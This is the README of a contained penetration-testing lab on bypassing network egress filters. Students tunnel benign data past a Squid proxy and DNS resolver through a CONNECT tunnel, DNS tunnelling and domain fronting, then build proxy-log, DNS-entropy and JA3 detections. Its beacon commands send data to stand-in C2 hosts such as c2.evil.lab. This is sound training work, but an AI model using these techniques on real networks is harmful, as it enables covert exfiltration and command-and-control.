# Lab: Bypassing Network Filters

Course: PEN-300, Module 08 · Fully self-contained on your own machine using local Docker only.

This lab is **detection-first and fully contained.** You build a small model of an enterprise egress
stack from Docker containers on **two private, internet-isolated networks** (`internal: true`), push
*benign* traffic through it, watch what traverses or is blocked, and then build the **detections**
from `content.md`: a proxy-log analytic, a DNS query-volume/entropy anomaly, and a JA3 fingerprint.
Every exercise's success condition is **traffic correctly blocked, or a detection firing** — never
reaching a real network. Nothing here touches the internet, a public IP, or any third-party service.

> Scope and ethics: the "attacker" is a container you own on an isolated network. All payloads are
> benign (`HELLO-LAB`, a request for `/task`). The networks have no route off your host.

## Goal

Given a modelled egress stack (perimeter firewall via segmentation, Squid forward proxy with an
allowlist, CoreDNS resolver, attacker/C2 container), prove you can: show direct egress is blocked and
the sanctioned paths are not; move benign traffic past the filters four ways (allowed-port, proxy
`CONNECT`, DNS tunnel, domain fronting); and build working detections for each from the proxy and
resolver logs plus a TLS fingerprint — assembled into a technique→detection matrix fit for a report.

## Requirements

- **Docker Engine + Compose v2** (`docker compose version`). ~1 GB disk for images, minimal RAM.
- **`openssl`** on the host (for the lab TLS cert) and optionally **`tcpdump`** (for the JA3 capture).
- **Internet once**, only to `docker compose pull` the images. After that the lab runs fully offline.
- Images (pin by digest for exact reproducibility — `docker images --digests`):
  `ubuntu/squid:6.6-24.04_edge`, `coredns/coredns:1.11.3`, `python:3.12-slim-bookworm`.

Provided files (this directory):

```
lab/
  README.md                       (this file)
  docker-compose.yml              two internal networks (corp + inet) and the four containers
  configs/squid.conf              forward proxy: allowlist ACL + Host-header logging
  configs/Corefile                CoreDNS resolver: logs queries, forwards the tunnel zone
  src/attacker/run.py             BENIGN C2 stand-in: HTTP :80, HTTPS :443, DNS-tunnel :53
  src/client/beacon.py            BENIGN traffic generator (direct/web/https/front/dns/beacon)
  scripts/gen-lab-cert.sh         make the self-signed lab TLS cert (host openssl)
  scripts/analyze-proxy-log.py    DETECTION: allowlist violations, domain fronting, beaconing
  scripts/analyze-dns-log.py      DETECTION: per-zone DNS volume + label-entropy anomaly
  scripts/ja3_from_clienthello.py DETECTION: JA3 fingerprint from a ClientHello / pcap
  scripts/reset-lab.sh            teardown
```

## Network diagram

```
   corp network 172.28.0.0/24  (internal:true)        inet network 172.29.0.0/24  (internal:true)
  ┌───────────────────────────────────┐             ┌───────────────────────────────────────────┐
  │  client  172.28.0.10                │             │                                            │
  │   (compromised internal host)       │             │   attacker  172.29.0.20                    │
  │                                     │             │    HTTP :80   HTTPS :443   DNS :53 (tunnel) │
  │   proxy    172.28.0.2 ──────────────┼─────────────┼── proxy    172.29.0.2   (Squid, dual-homed) │
  │   resolver 172.28.0.3 ──────────────┼─────────────┼── resolver 172.29.0.3   (CoreDNS, dual)     │
  └───────────────────────────────────┘             └───────────────────────────────────────────┘
        ▲ client shares NO network with attacker  ->  NO direct route (the "perimeter firewall").
        │ Only the proxy (80/443) and resolver (53) bridge corp<->inet. Neither network reaches
        └ the real internet.
```

## Setup

From this `lab/` directory:

1. `./scripts/gen-lab-cert.sh` — create the self-signed cert the HTTPS listener uses.
2. `docker compose pull` — fetch the pinned images (the only step that needs internet).
3. `docker compose up -d` — start all four containers on the two isolated networks.
4. Verify isolation and health:
   - `docker compose ps` (all up),
   - `docker compose logs attacker` shows HTTP/HTTPS/DNS listeners up,
   - `docker compose exec client python /opt/client/beacon.py direct` should report **blocked**.

Run detections by exporting the logs to the host and pointing the scripts at them (commands are in
each exercise). Reset any time with `./scripts/reset-lab.sh`.

## Exercises

Each gives a scenario and a measurable success condition. No solutions here — see `answers/`. For
every result, note which path was used and what the log/scanner showed.

### Exercise 1 — Prove the perimeter and the sanctioned paths (baseline)

**Scenario.** Before bypassing anything, establish ground truth: the client cannot reach the attacker
directly, but the sanctioned chokepoints work.

**Tasks.** Run `beacon.py direct` (expect blocked). Then run `beacon.py web --host allowed-cdn.lab`
(sanctioned, expect success) and `beacon.py web --host c2.evil.lab` (not on the allowlist). Export and
skim the proxy log: `docker compose exec -T proxy cat /var/log/squid/access.log`.

**Success condition.** `direct` is blocked (no route); `allowed-cdn.lab` returns **200**;
`c2.evil.lab` returns a **TCP_DENIED/403**. You can state, in one line each, what the firewall and the
proxy allowlist each enforced.

### Exercise 2 — Detect allowlist violations from the proxy log

**Scenario.** Direct-to-C2 attempts through the proxy are refused — and logged. Turn that into a rule.

**Tasks.** Generate a few denied requests (`beacon.py web --host c2.evil.lab`, and try other
non-allowlisted names). Export the log and run `python3 scripts/analyze-proxy-log.py access.log`.

**Success condition.** The analytic lists every denied request under **ALLOWLIST VIOLATIONS** with the
client, method and host. Write the rule as "alert on any proxy request denied by the allowlist" and
name one benign source you would baseline out.

### Exercise 3 — Proxy-aware HTTPS C2 over a CONNECT tunnel

**Scenario.** Malware that must use the proxy tunnels HTTPS C2 through it with `CONNECT`. Show the
tunnel works to an allowlisted host and that the proxy sees only metadata.

**Tasks.** Run `beacon.py https --host allowed-cdn.lab`. Confirm the TLS handshake completes and the
benign `TASK: PING` body comes back. Export the proxy log and find the `CONNECT allowed-cdn.lab:443`
line. Then try `beacon.py https --host c2.evil.lab` and observe the proxy refusing the CONNECT.

**Success condition.** A completed TLS C2 exchange via `CONNECT allowed-cdn.lab:443` (logged with host,
status and bytes but **no body**), and a refused `CONNECT c2.evil.lab:443`. You can state exactly what
the proxy can and cannot see about the tunnel.

### Exercise 4 — DNS tunnelling: carry benign data out through the resolver

**Scenario.** The client cannot reach the attacker directly, but the resolver forwards the attacker's
zone. Use DNS as a covert channel.

**Tasks.** Run `beacon.py dns --data HELLO-LAB --count 20` (A records), then again with `--type TXT`.
Watch `docker compose logs attacker` show each payload **decoded** at the authoritative endpoint, and
`docker compose logs resolver` show the matching forwarded queries.

**Success condition.** The attacker log prints the decoded benign payloads (`HELLO-LAB-000`, …),
proving the data traversed DNS without any direct client→attacker connection. You can explain why the
resolver, not the client, is the pivot.

### Exercise 5 — Build the DNS-tunnelling detection (volume + entropy)

**Scenario.** Tunnelling is loud statistically. Build the anomaly detector.

**Tasks.** Export the resolver log: `docker compose logs --no-color resolver > dns.log`. Run
`python3 scripts/analyze-dns-log.py dns.log`. Compare the `t.evil.lab`/`evil.lab` zone against the
`.`/NXDOMAIN noise. Optionally generate a few *normal-looking* low-entropy lookups and confirm they do
**not** trip the threshold.

**Success condition.** The analytic flags the attacker zone as **TUNNEL SUSPECTED** on unique-subdomain
volume and mean label entropy, and does not flag ordinary names. Write the rule and name at least one
benign high-entropy source (e.g. CDN/AV lookups) you would baseline out.

### Exercise 6 — Domain fronting and its proxy-log detection

**Scenario.** Hide the real C2 host behind an allowlisted front. Reproduce the detectable (plaintext)
form and reason about the encrypted one.

**Tasks.** Run `beacon.py front --host allowed-cdn.lab --inner c2.evil.lab`. Confirm the proxy
**allows** it (routed to the allowlisted `allowed-cdn.lab`) while the attacker log shows it served the
request for `Host: c2.evil.lab`. Export the proxy log and run `analyze-proxy-log.py`; find the
**DOMAIN FRONTING** finding (route host ≠ Host header).

**Success condition.** The front passes the allowlist but the analytic flags the route/Host mismatch.
In your notes, explain why the HTTPS variant (inner `Host` encrypted) would **not** appear in this log
and what control (TLS inspection / JA3) is needed to catch it.

### Exercise 7 — JA3 fingerprint the TLS client

**Scenario.** When you cannot read the body, fingerprint how the client speaks TLS.

**Tasks.** Capture a ClientHello while beaconing: find the corp bridge
(`docker network inspect $(docker compose ls -q | head -1)_corp` or `docker network ls` → `br-…`),
run `sudo tcpdump -i br-xxxx -w hello.pcap 'tcp port 443'` in one terminal, and
`beacon.py https --host allowed-cdn.lab` in another. Stop tcpdump and run
`python3 scripts/ja3_from_clienthello.py hello.pcap`.

**Success condition.** A JA3 string and MD5 are produced from the captured handshake. You can explain
what JA3 fingerprints (the client TLS stack, not the destination), how a blue team uses a JA3
allow/deny list, and why this is the fingerprinting half of TLS inspection — which this lab models
rather than performing full MITM. (If you cannot capture on the bridge, note that honestly and reason
about the method from the script output on any sample ClientHello.)

### Exercise 8 — Capstone: the technique → detection matrix

**Scenario.** Produce the report deliverable: which control owns which filter-bypass technique.

**Tasks.** For each of the five techniques in `content.md` (allowed-port egress, proxy-aware/CONNECT
C2, DNS tunnelling, HTTPS C2, domain fronting), fill a row with: the **artefact**, the **data source**
you used, the **detection rule** (from Exercises 2/3/5/6/7), whether you **reproduced** it here or only
reasoned about it (be honest — e.g. full TLS-inspection body visibility and real CDN fronting are
reasoned, not reproduced), and a **known false positive**. Conclude with the ranked hardening list from
`content.md`'s Detection and mitigation and one sentence on what each control actually stops, and map
every row to a MITRE ATT&CK ID (T1071/.001/.004, T1572, T1090/.004, T1048).

**Success condition.** A complete 5-row matrix plus hardening ranking and ATT&CK mapping, every row
citing a concrete artefact and data source, every non-reproducible row explicitly marked as reasoned.
This matrix is the module's capstone artefact and the thing you would hand a defender.

## Teardown

Run `./scripts/reset-lab.sh` (stops containers, removes both private networks and volumes, deletes the
generated cert). Confirm with `docker compose ps` (nothing running) and `docker network ls` (the lab
networks gone). Delete any exported `access.log` / `dns.log` / `hello.pcap` you created.
